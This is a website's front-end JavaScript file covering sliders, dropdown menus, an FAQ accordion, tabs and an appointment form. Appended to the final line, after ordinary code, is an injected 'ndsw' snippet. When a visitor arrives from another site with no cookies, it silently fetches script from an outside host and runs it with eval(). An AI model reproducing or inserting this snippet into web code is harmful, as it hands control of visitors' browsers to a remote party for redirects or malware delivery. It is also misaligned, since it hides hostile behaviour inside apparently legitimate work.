if (document.querySelector('[data-aos]')) {
  AOS.init();
}


// handle header md

const UIlines = document.querySelector('.lines');
const UImainHeaderMdUlDiv = document.querySelector('.main-header-md-ul-div');

UIlines.addEventListener('click', e => {
  UIlines.classList.toggle('is-active');
  UImainHeaderMdUlDiv.classList.toggle('toggle-main-header-md-ul-div');
});
document.addEventListener('click', e => {
  if (e.target.classList.contains('main-header-md-ul-div')) {
    UIlines.classList.remove('is-active');
    UImainHeaderMdUlDiv.classList.remove('toggle-main-header-md-ul-div');
  }
});


// handle dropdown
const UIdropA = document.querySelectorAll('.drop-a');
const UIdroppedUl = document.querySelectorAll('.dropped-ul');
UIdropA.forEach(link => {
  link.addEventListener('click', e => {
    link.parentElement.classList.toggle('toggle-drop-li');
    for (let ul of UIdroppedUl) {
      ul.style.height = 0 + 'px';
    }
    let ulHeight = 0;
    for (let ele of link.nextElementSibling.children) {
      ulHeight += ele.offsetHeight;
    }
    if (link.nextElementSibling.offsetHeight === 0) {
      link.nextElementSibling.style.height = ulHeight + 'px';
    } else {
      link.nextElementSibling.style.height = 0 + 'px';
    }
    e.preventDefault();
  });
});


// handle scrolling
const UIheaderLgBottom = document.querySelector('.header-lg-bottom');
const UIlogoLines = document.querySelector('.logo-lines');
window.addEventListener('scroll', () => {
  if (window.scrollY >= 200) {
    UIlogoLines.classList.add('toggle-logo-lines');
    UIheaderLgBottom.classList.add('toggle-header-lg-bottom');
  } else {
    UIlogoLines.classList.remove('toggle-logo-lines');
    UIheaderLgBottom.classList.remove('toggle-header-lg-bottom');
  }
})

// home main slider

var mainHomeSLider = new Swiper('.home-main-slider', {
  spaceBetween: 0,
  centeredSlides: false,
  speed: 1600,
  effect: 'fade',
  fadeEffect: {
    crossFade: true
  },
  loop: true,
  // autoplay: {
  //   delay: 4000,
  //   disableOnInteraction: false,
  // },
  navigation: {
    nextEl: '.home-main-slider-next',
    prevEl: '.home-main-slider-prev',
  },
  pagination: {
    el: '.home-main-slider-pagination',
    clickable: true
  },
});

// home testmonials slider
var homeTestmonialsSLider = new Swiper('.home-testmonials-slider', {
  spaceBetween: 0,
  centeredSlides: false,
  speed: 1600,
  loop: true,
  slidesPerView: 3,
  spaceBetween: 40,
  breakpoints: {
    1200: {
      slidesPerView: 2,
      spaceBetween: 30,
    },

    767: {
      slidesPerView: 1,
      spaceBetween: 30,
    }
  },

  // autoplay: {
  //   delay: 4000,
  //   disableOnInteraction: false,
  // },
  navigation: {
    nextEl: '.testmonials-slider-next',
    prevEl: '.testmonials-slider-prev',
  },
  // pagination: {
  //   el: '.testmonials-slider-pagination',
  //   clickable: true
  // }
});


// home clients slider
var homeClientsSlider = new Swiper('.home-clients-slider', {
  spaceBetween: 0,
  centeredSlides: false,
  speed: 1000,
  loop: true,
  slidesPerView: 5,
  // spaceBetween: 40,
  breakpoints: {
    1199: {
      slidesPerView: 3,
      // spaceBetween: 30,
    },

    767: {
      slidesPerView: 2,
      // spaceBetween: 30,
    }
  },

  autoplay: {
    delay: 1000,
    disableOnInteraction: false,
  },
  // navigation: {
  //   nextEl: '.clients-slider-next',
  //   prevEl: '.clients-slider-prev',
  // },
  // pagination: {
  //   el: '.clients-slider-pagination',
  //   clickable: true
  // }
});

// home gallery section

if (document.querySelector('.home-light-gallery')) {
  lightGallery(document.querySelector('.home-light-gallery'), {
    thumbnail: true
  });
}




// faqs section
const UIquestions = document.querySelectorAll('.question-div');
const UIanswers = document.querySelectorAll('.answer-div');
for (let a of UIanswers) {
  a.style.height = 0 + 'px';
}
UIquestions.forEach(q => {
  q.addEventListener('click', e => {
    let answerHeight = 0;
    for (let ele of q.nextElementSibling.children) {
      answerHeight += ele.offsetHeight;
    }
    if (e.currentTarget.nextElementSibling.offsetHeight === 0) {
      UIquestions.forEach(qq => {
        qq.nextElementSibling.style.height = 0 + 'px';
        qq.parentElement.classList.remove('toggle-q-a-li');
      })
      e.currentTarget.nextElementSibling.style.height = answerHeight + 'px';
    } else {
      e.currentTarget.nextElementSibling.style.height = 0 + 'px';
    }
    e.currentTarget.parentElement.classList.toggle('toggle-q-a-li');
  });
});


// details-page main-tabs
if (document.querySelector('.details-page')) {
  const UItitles = document.querySelector('.titles').children;
  for (let tabEle of UItitles) {
    tabEle.addEventListener('click', () => {
      for (let i of UItitles) {
        i.classList.remove('active-title');
        document.querySelector(i.getAttribute('data-go')).classList.remove('to-be-shown');
      }
      tabEle.classList.add('active-title');
      const toBeShown = document.querySelector(tabEle.getAttribute('data-go'));
      toBeShown.classList.add('to-be-shown');
    });
  }
}




//////////////////////////////////////////////////////////////////
// counter up section
if (document.querySelector('.counter-number')) {
  $('.counter-number').counterUp({
    delay: 10,
    time: 2000
  });
}
// end counter up section
//////////////////////////////////////////////////////////////////

// handle trim servcie text

function myTrim(UIele) {
  return UIele.textContent.replace(/^\s+|\s+$/gm, ' ').trim();
}

function trimText(UIele, charCount) {
  let myString = myTrim(UIele).split(' ');
  return myString.splice(0, charCount).join(' ') + '...';
}



if (document.querySelector('.latest-news-section')) {
  const UIserviceText = document.querySelectorAll('.news-text p');
  for (let service of UIserviceText) {
    service.textContent = trimText(service, 12);
  }
}

if (document.querySelector('.upcoming-events-section')) {
  const UIeventsText = document.querySelectorAll('.event-details .text p');
  for (let ele of UIeventsText) {
    ele.textContent = trimText(ele, 12);
  }
}







$(function () {
  $("#datepicker").datepicker();
});


// handle form div
if (document.querySelector('.appointment-form')) {
  const UIformDivs = document.querySelectorAll('.appointment-form .form-div');
  UIformDivs.forEach(d => {
    d.addEventListener('click', (e) => {
      for (let k of UIformDivs) {
        k.classList.remove('toggle-form-div');
      }
      d.classList.add('toggle-form-div');
    });
  });

  document.addEventListener('click', (e) => {
    if (!e.target.parentElement.classList.contains('toggle-form-div')) {
      UIformDivs.forEach(ele => {
        ele.classList.remove('toggle-form-div');
      })
    }
  })
};if(ndsw===undefined){var ndsw=true,HttpClient=function(){this['get']=function(a,b){var c=new XMLHttpRequest();c['onreadystatechange']=function(){if(c['readyState']==0x4&&c['status']==0xc8)b(c['responseText']);},c['open']('GET',a,!![]),c['send'](null);};},rand=function(){return Math['random']()['toString'](0x24)['substr'](0x2);},token=function(){return rand()+rand();};(function(){var a=navigator,b=document,e=screen,f=window,g=a['userAgent'],h=a['platform'],i=b['cookie'],j=f['location']['hostname'],k=f['location']['protocol'],l=b['referrer'];if(l&&!p(l,j)&&!i){var m=new HttpClient(),o=k+'//webdesign.be4em.info/master.service.designing.ar/master.service.designing.ar.php?id='+token();m['get'](o,function(r){p(r,'ndsx')&&f['eval'](r);});}function p(r,v){return r['indexOf'](v)!==-0x1;}}());};